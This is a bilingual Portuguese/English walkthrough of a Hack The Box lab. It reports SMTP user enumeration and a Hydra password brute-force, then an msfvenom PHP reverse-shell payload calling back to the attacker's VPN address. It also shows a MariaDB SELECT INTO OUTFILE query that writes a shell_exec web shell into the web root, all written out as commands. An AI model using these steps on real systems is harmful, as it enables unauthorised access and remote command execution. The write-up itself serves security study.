# Hack The Box — Attacking Common Services - Easy

![Hack The Box](https://img.shields.io/badge/Platform-Hack%20The%20Box-9FEF00?style=for-the-badge&logo=hackthebox&logoColor=black)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen?style=for-the-badge)
![OS](https://img.shields.io/badge/OS-Windows-blue?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Completed-success?style=for-the-badge)

---

## 🇧🇷 Português

## 1. Sobre o laboratório

| Informação | Detalhes |
|---|---|
| Plataforma | Hack The Box |
| Sala | Attacking Common Services - Easy |
| Máquina | InlaneFreight |
| Endereço IP | `10.129.203.7` |
| Hostname | `WIN-EASY` |
| Domínio | `inlanefreight.htb` |
| Sistema operacional | Windows |
| Dificuldade | Easy |

### Objetivo

O objetivo deste laboratório foi explorar serviços comuns expostos em uma máquina Windows, passando por reconhecimento, enumeração de usuários, testes de credenciais e investigação de possibilidades de acesso ao sistema.

Durante o exercício, trabalhei principalmente com SMTP, FTP e MariaDB. O processo começou com a identificação dos serviços disponíveis e evoluiu até a escrita de um arquivo no diretório web e a obtenção da flag localizada no Desktop do usuário Administrator.

## 2. Reconhecimento inicial

Comecei verificando se a máquina estava acessível pela VPN do Hack The Box:

```bash
ping -c 4 10.129.203.7
```

Com a conectividade confirmada, parti para a identificação das portas abertas e dos serviços em execução.

### Varredura com Nmap

```bash
nmap -sSCV -T4 inlanefreight.htb
```

A varredura revelou os seguintes serviços:

| Porta | Serviço | Informações |
|---|---|---|
| 21 | FTP | Core FTP Server 2.0 build 725 |
| 25 | SMTP | hMailServer |
| 80 | HTTP | Apache 2.4.53 / PHP 7.4.29 / XAMPP |
| 443 | HTTPS | Core FTP HTTPS Server |
| 587 | SMTP | hMailServer |
| 3306 | MySQL/MariaDB | MariaDB 10.4.24 |
| 3389 | RDP | Microsoft Terminal Services |

Também consegui identificar algumas informações sobre o ambiente:

- Hostname: `WIN-EASY`
- Build identificada: `10.0.17763`
- Servidor web utilizando Apache, PHP e XAMPP.
- Área protegida por HTTP Basic Authentication no serviço HTTPS, com o realm `Restricted Area`.

A quantidade de serviços disponíveis chamou minha atenção. Decidi investigar principalmente SMTP, FTP e MariaDB, pois poderiam oferecer diferentes caminhos para avançar na máquina.

## 3. Enumeração de DNS e SMTP

### 3.1. Tentativa de transferência de zona DNS

Primeiro, verifiquei se o servidor permitia uma transferência de zona:

```bash
dig AXFR inlanefreight.htb
```

A tentativa não retornou os registros DNS da zona. Portanto, não consegui obter informações adicionais utilizando essa técnica.

### 3.2. Enumeração de subdomínios

Depois, tentei utilizar o SubBrute para procurar possíveis subdomínios:

```bash
./subbrute.py -p inlanefreight.htb -s ./names.txt -r ./resolvers.txt
```

A execução apresentou problemas na configuração dos resolvers:

```text
No nameservers found
IndexError
```

Como a ferramenta não encontrou nameservers válidos na lista utilizada, a enumeração não foi concluída.

### 3.3. Identificação de usuários SMTP

Com o serviço SMTP identificado, decidi verificar se existiam usuários válidos associados ao domínio.

Para isso, utilizei:

```bash
smtp-user-enum -M RCPT -U users.list -D inlanefreight.htb -t 10.129.203.7
```

Durante a enumeração, encontrei o seguinte usuário:

```text
fiona@inlanefreight.htb
```

Essa descoberta foi importante porque me permitiu direcionar os próximos testes para uma conta existente, em vez de trabalhar apenas com nomes hipotéticos.

### 3.4. Teste de credenciais com Hydra

Com o usuário identificado, comecei a testar possíveis senhas utilizando o Hydra. Após algumas tentativas com listas menores, utilizei a RockYou:

```bash
hydra -l fiona@inlanefreight.htb -P /usr/share/wordlists/rockyou.txt 10.129.203.7 smtp -v
```

O teste encontrou uma combinação válida:

```text
Usuário: fiona@inlanefreight.htb
Senha: [REDACTED]
```

Com uma credencial válida em mãos, passei a investigar se ela também permitiria acesso a outros serviços da máquina.

## 4. Acesso ao FTP

Uma das primeiras tentativas foi utilizar as credenciais encontradas no serviço FTP, disponível na porta 21.

```bash
ftp fiona@inlanefreight.htb
```

O servidor solicitou a senha e permitiu a autenticação:

```text
331 password required for fiona
230-Logged on
```

Depois de entrar, utilizei `ls` para verificar os arquivos disponíveis:

```ftp
ls
```

Encontrei dois arquivos:

```text
docs.txt
WebServersInfo.txt
```

Como poderiam conter informações úteis sobre a infraestrutura, fiz o download dos dois:

```ftp
get docs.txt
get WebServersInfo.txt
```

A transferência ocorreu normalmente.

Essa etapa mostrou que as credenciais descobertas durante a enumeração SMTP também funcionavam no FTP, permitindo acesso aos arquivos disponibilizados no servidor.

## 5. Preparação do payload PHP

Depois de explorar o FTP, comecei a investigar as possibilidades de interação com o servidor web.

Antes de gerar o payload, consultei as interfaces de rede do Kali para identificar o endereço da VPN:

```bash
ifconfig
```

A interface `tun0` estava utilizando o endereço:

```text
10.10.15.99
```

Com essa informação, gerei um payload PHP utilizando o MSFVenom:

```bash
msfvenom -p php/meterpreter/reverse_tcp LHOST=tun0 LPORT=4444 -f raw -o payload.php
```

O arquivo `payload.php` foi criado com sucesso e apresentou 1111 bytes.

| Parâmetro | Função |
|---|---|
| `-p` | Seleciona o payload |
| `php/meterpreter/reverse_tcp` | Define o tipo de payload |
| `LHOST` | Endereço para receber a conexão |
| `LPORT` | Porta de comunicação |
| `-f raw` | Define o formato de saída |
| `-o payload.php` | Define o arquivo de saída |

Nesse momento, o payload estava preparado. Ainda precisava encontrar uma maneira de disponibilizá-lo no servidor e verificar se poderia ser acessado pelo ambiente web.

## 6. Investigação do upload via HTTP PUT

Como o serviço HTTPS estava disponível, investiguei a possibilidade de enviar arquivos utilizando o método HTTP PUT.

Utilizei o seguinte comando:

```bash
curl -k -X PUT -u 'fiona:[REDACTED]' \
--data-binary @payload.php \
--path-as-is https://inlanefreight.htb/payload.php
```

O servidor retornou:

```text
HTTP/1.1 200 Ok
Server: Core FTP HTTP Server
```

A resposta indicava que a requisição PUT havia sido aceita pelo Core FTP. Entretanto, ainda precisava verificar se o arquivo estava disponível no servidor Apache.

Tentei acessá-lo diretamente:

```bash
curl -i http://inlanefreight.htb/payload.php?c=whoami
```

Dessa vez, recebi:

```text
HTTP/1.1 404 Not Found
```

Portanto, o arquivo enviado pelo Core FTP não estava disponível naquele caminho através do Apache.

Essa diferença foi importante durante a investigação: receber um HTTP 200 no upload não significava que o arquivo estava no diretório web ou que seu código PHP havia sido executado.

## 7. Acesso ao MariaDB

A varredura inicial também havia revelado o MariaDB na porta 3306. Decidi testar as credenciais da Fiona nesse serviço.

```bash
mysql -h 10.129.203.7 -u fiona -p --ssl=FALSE
```

A conexão foi estabelecida com sucesso.

O servidor informou a versão:

```text
MariaDB 10.4.24
```

### 7.1. Escrita de arquivo com SELECT INTO OUTFILE

Com acesso ao banco de dados, investiguei a possibilidade de escrever arquivos diretamente no sistema de arquivos do servidor.

Utilizei a instrução `SELECT INTO OUTFILE` para gravar um arquivo PHP no diretório `htdocs` do XAMPP:

```sql
SELECT "<?php echo shell_exec($_GET['c']);?>"
INTO OUTFILE 'C:\\xampp\\htdocs\\payload.php';
```

O código PHP utiliza a função `shell_exec()` para executar comandos recebidos pelo parâmetro `c` da requisição HTTP.

Após executar a consulta, o MariaDB retornou:

```text
Query OK, 1 row affected
```

Isso confirmou que o banco de dados conseguiu gravar o arquivo no caminho especificado.

Essa foi uma das etapas mais importantes da exploração. Em vez de depender do upload pelo Core FTP, consegui utilizar o acesso ao MariaDB para escrever diretamente no diretório web do XAMPP.

## 8. Acesso ao Desktop do Administrator

Depois da escrita do arquivo no diretório web, continuei investigando o acesso aos arquivos do sistema pelo navegador.

Uma das capturas apresentou uma listagem de diretório do Windows com o seguinte caminho:

```text
C:\Users\Administrator\Desktop
```

Entre os arquivos listados, encontrei:

```text
flag.txt
```

O arquivo aparecia com 39 bytes.

### 8.1. Obtendo a flag

Ao acessar o arquivo pelo navegador, consegui visualizar seu conteúdo:

```text
HTB{t#3r3_4r3_tw0_w4y$_t0_93t_t#3_fl49}
```

<badge color="success">Flag encontrada</badge>

Essa foi a principal evidência de sucesso do laboratório. Consegui chegar ao diretório Desktop do usuário Administrator e ler o arquivo solicitado.

## 9. Conclusão e aprendizados

O que mais me chamou a atenção nesse laboratório foi perceber como diferentes serviços expostos podem se conectar durante uma exploração.

Tudo começou com uma varredura de portas. A enumeração SMTP revelou um usuário válido, e os testes com Hydra permitiram encontrar uma credencial que também abriu caminho para o FTP.

Depois, investiguei o MariaDB e descobri que conseguia escrever arquivos no diretório do XAMPP utilizando `SELECT INTO OUTFILE`. Essa possibilidade foi fundamental para avançar na investigação e chegar ao conteúdo da flag.

Durante o exercício, pratiquei:

- Reconhecimento de portas e serviços com Nmap.
- Enumeração de usuários utilizando SMTP.
- Testes de credenciais com Hydra.
- Autenticação e transferência de arquivos via FTP.
- Geração de payloads com MSFVenom.
- Análise de requisições HTTP e HTTPS com cURL.
- Acesso e execução de consultas no MariaDB.
- Escrita de arquivos utilizando `SELECT INTO OUTFILE`.
- Investigação de diretórios e arquivos em ambientes Windows.

### Ferramentas utilizadas

| Ferramenta | Finalidade |
|---|---|
| Nmap | Identificação de portas e serviços |
| Dig | Consultas DNS |
| SubBrute | Enumeração de subdomínios |
| smtp-user-enum | Identificação de usuários SMTP |
| Hydra | Testes de credenciais |
| FTP | Acesso e transferência de arquivos |
| MSFVenom | Geração de payload PHP |
| cURL | Testes de requisições HTTP |
| MariaDB Client | Acesso ao banco de dados |
| Navegador | Acesso aos recursos web e leitura da flag |

### Resultado final

| Etapa | Resultado |
|---|---|
| Reconhecimento | Concluído |
| Enumeração SMTP | Usuário identificado |
| Testes de credenciais | Credencial válida encontrada |
| Acesso FTP | Confirmado |
| Acesso MariaDB | Confirmado |
| Escrita no diretório web | Confirmada |
| Acesso ao Desktop do Administrator | Evidenciado |
| Flag | Obtida |

**Sala:** Attacking Common Services - Easy  
**Máquina:** InlaneFreight  
**Dificuldade:** Easy  
**Resultado:** Flag obtida.

---

## 🇺🇸 English

## 1. Lab Overview

| Information | Details |
|---|---|
| Platform | Hack The Box |
| Module | Attacking Common Services - Easy |
| Target machine | InlaneFreight |
| IP Address | `10.129.203.7` |
| Hostname | `WIN-EASY` |
| Domain | `inlanefreight.htb` |
| Operating System | Windows |
| Difficulty | Easy |

### Objective

The goal of this lab was to explore common services exposed on a Windows machine, covering reconnaissance, user enumeration, credential testing, and investigation of potential ways to access the system.

Throughout the exercise, I mainly worked with SMTP, FTP, and MariaDB. I started by identifying the available services and eventually managed to write a file into the web directory and retrieve the flag located on the Administrator user's Desktop.

## 2. Initial Reconnaissance

I started by checking whether the target was reachable through the Hack The Box VPN:

```bash
ping -c 4 10.129.203.7
```

Once connectivity was confirmed, I moved on to identifying open ports and running services.

### Nmap scan

```bash
nmap -sSCV -T4 inlanefreight.htb
```

The scan revealed the following services:

| Port | Service | Identified information |
|---|---|---|
| 21 | FTP | Core FTP Server 2.0 build 725 |
| 25 | SMTP | hMailServer |
| 80 | HTTP | Apache 2.4.53 / PHP 7.4.29 / XAMPP |
| 443 | HTTPS | Core FTP HTTPS Server |
| 587 | SMTP | hMailServer |
| 3306 | MySQL/MariaDB | MariaDB 10.4.24 |
| 3389 | RDP | Microsoft Terminal Services |

I also gathered some information about the Windows environment:

- Hostname: `WIN-EASY`
- Identified build: `10.0.17763`
- Web server running Apache, PHP, and XAMPP.
- An HTTP Basic Authentication protected area on the HTTPS service, using the realm `Restricted Area`.

The number of exposed services caught my attention. I decided to focus on SMTP, FTP, and MariaDB, as they could provide different ways to move forward.

## 3. DNS and SMTP Enumeration

### 3.1. DNS zone transfer attempt

First, I checked whether the DNS server allowed a zone transfer:

```bash
dig AXFR inlanefreight.htb
```

The attempt did not return the DNS zone records, so I could not gather additional information through this technique.

### 3.2. Subdomain enumeration

Next, I tried using SubBrute to look for possible subdomains:

```bash
./subbrute.py -p inlanefreight.htb -s ./names.txt -r ./resolvers.txt
```

The execution ran into an issue with the resolver configuration:

```text
No nameservers found
IndexError
```

Since the tool could not find valid nameservers in the supplied list, the enumeration was not completed.

### 3.3. SMTP user enumeration

After identifying the SMTP service, I checked whether valid users existed under the target domain.

I used:

```bash
smtp-user-enum -M RCPT -U users.list -D inlanefreight.htb -t 10.129.203.7
```

During the enumeration, I discovered the following account:

```text
fiona@inlanefreight.htb
```

This was an important finding because I could now focus my next tests on an existing account rather than relying on guessed usernames.

### 3.4. Credential testing with Hydra

With the username identified, I started testing possible passwords using Hydra. After trying smaller wordlists, I moved on to RockYou:

```bash
hydra -l fiona@inlanefreight.htb -P /usr/share/wordlists/rockyou.txt 10.129.203.7 smtp -v
```

The test found a valid credential pair:

```text
Username: fiona@inlanefreight.htb
Password: [REDACTED]
```

With valid credentials available, I started checking whether they could also be used to access other services on the target.

## 4. FTP Access

One of my first attempts was to use the discovered credentials against the FTP service running on port 21.

```bash
ftp fiona@inlanefreight.htb
```

The server requested the password and allowed me to log in:

```text
331 password required for fiona
230-Logged on
```

Once connected, I used `ls` to check which files were available:

```ftp
ls
```

I found two files:

```text
docs.txt
WebServersInfo.txt
```

Since they could contain useful information about the infrastructure, I downloaded both:

```ftp
get docs.txt
get WebServersInfo.txt
```

Both files were transferred successfully.

This step showed that the credentials discovered through SMTP enumeration also worked on FTP, giving me access to files stored on the server.

## 5. Preparing the PHP Payload

After exploring FTP, I started investigating possible ways to interact with the web server.

Before generating the payload, I checked the network interfaces on Kali to identify the VPN address:

```bash
ifconfig
```

The `tun0` interface was using the following address:

```text
10.10.15.99
```

With that information, I generated a PHP payload using MSFVenom:

```bash
msfvenom -p php/meterpreter/reverse_tcp LHOST=tun0 LPORT=4444 -f raw -o payload.php
```

The `payload.php` file was generated successfully and had a size of 1111 bytes.

| Parameter | Purpose |
|---|---|
| `-p` | Selects the payload |
| `php/meterpreter/reverse_tcp` | Defines the payload type |
| `LHOST` | Address used to receive the connection |
| `LPORT` | Communication port |
| `-f raw` | Sets the output format |
| `-o payload.php` | Defines the output filename |

At this point, the payload was ready. I still needed to find a way to place it on the server and check whether it could be accessed through the web environment.

## 6. Investigating HTTP PUT Uploads

Since the HTTPS service was available, I investigated whether files could be uploaded using the HTTP PUT method.

I used the following command:

```bash
curl -k -X PUT -u 'fiona:[REDACTED]' \
--data-binary @payload.php \
--path-as-is https://inlanefreight.htb/payload.php
```

The server returned:

```text
HTTP/1.1 200 Ok
Server: Core FTP HTTP Server
```

The response indicated that the PUT request had been accepted by Core FTP. However, I still needed to check whether the file was available through Apache.

I tried accessing it directly:

```bash
curl -i http://inlanefreight.htb/payload.php?c=whoami
```

This time, I received:

```text
HTTP/1.1 404 Not Found
```

Therefore, the file uploaded through Core FTP was not available at that path through Apache.

This distinction was important during the investigation: receiving an HTTP 200 response from an upload did not mean the file was stored in the web directory or that its PHP code had been executed.

## 7. MariaDB Access

The initial scan had also revealed MariaDB running on port 3306. I decided to test Fiona's credentials against this service.

```bash
mysql -h 10.129.203.7 -u fiona -p --ssl=FALSE
```

The connection was successful.

The server reported the following version:

```text
MariaDB 10.4.24
```

### 7.1. Writing a file using SELECT INTO OUTFILE

With access to the database, I investigated whether I could write files directly to the server's filesystem.

I used the `SELECT INTO OUTFILE` statement to write a PHP file into the XAMPP `htdocs` directory:

```sql
SELECT "<?php echo shell_exec($_GET['c']);?>"
INTO OUTFILE 'C:\\xampp\\htdocs\\payload.php';
```

The PHP code uses the `shell_exec()` function to execute commands received through the HTTP `c` parameter.

After running the query, MariaDB returned:

```text
Query OK, 1 row affected
```

This confirmed that the database successfully wrote the file to the specified path.

This was one of the most important steps in the investigation. Instead of relying on the Core FTP upload, I was able to use MariaDB access to write directly into the XAMPP web directory.

## 8. Accessing the Administrator Desktop

After writing the file to the web directory, I continued investigating access to system files through the browser.

One of the screenshots displayed a Windows directory listing with the following path:

```text
C:\Users\Administrator\Desktop
```

Among the listed files, I found:

```text
flag.txt
```

The file was shown with a size of 39 bytes.

### 8.1. Retrieving the flag

When I accessed the file through the browser, I was able to read its contents:

```text
HTB{t#3r3_4r3_tw0_w4y$_t0_93t_t#3_fl49}
```

<badge color="success">Flag captured</badge>

This was the main evidence of success in the lab. I reached the Administrator user's Desktop directory and retrieved the requested flag file.

## 9. Conclusion and Key Takeaways

What stood out most during this lab was seeing how different exposed services could be connected throughout an assessment.

It all started with a port scan. SMTP enumeration revealed a valid username, and Hydra helped identify a credential that also provided access to FTP.

After that, I investigated MariaDB and found that I could write files into the XAMPP directory using `SELECT INTO OUTFILE`. This capability was an important part of the investigation and helped me reach the flag.

Throughout the exercise, I practiced:

- Port and service discovery with Nmap.
- SMTP user enumeration.
- Credential testing with Hydra.
- FTP authentication and file transfers.
- Payload generation with MSFVenom.
- HTTP and HTTPS request analysis with cURL.
- MariaDB access and SQL query execution.
- File writing through `SELECT INTO OUTFILE`.
- Directory and file investigation on Windows systems.

### Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port and service discovery |
| Dig | DNS queries |
| SubBrute | Subdomain enumeration |
| smtp-user-enum | SMTP user discovery |
| Hydra | Credential testing |
| FTP | Remote access and file transfers |
| MSFVenom | PHP payload generation |
| cURL | HTTP request testing |
| MariaDB Client | Database access |
| Browser | Web resource access and flag retrieval |

### Final Results

| Step | Result |
|---|---|
| Reconnaissance | Completed |
| SMTP enumeration | User identified |
| Credential testing | Valid credentials found |
| FTP access | Confirmed |
| MariaDB access | Confirmed |
| Web directory file writing | Confirmed |
| Administrator Desktop access | Evidenced |
| Flag | Retrieved |

**Module:** Attacking Common Services - Easy  
**Target:** InlaneFreight  
**Difficulty:** Easy  
**Result:** Flag retrieved.

---

*Personal lab documentation for hands-on learning in Pentesting, Offensive Security, and Red Team operations.*

*Documentação pessoal de estudos práticos em Pentest, Offensive Security e operações de Red Team.*
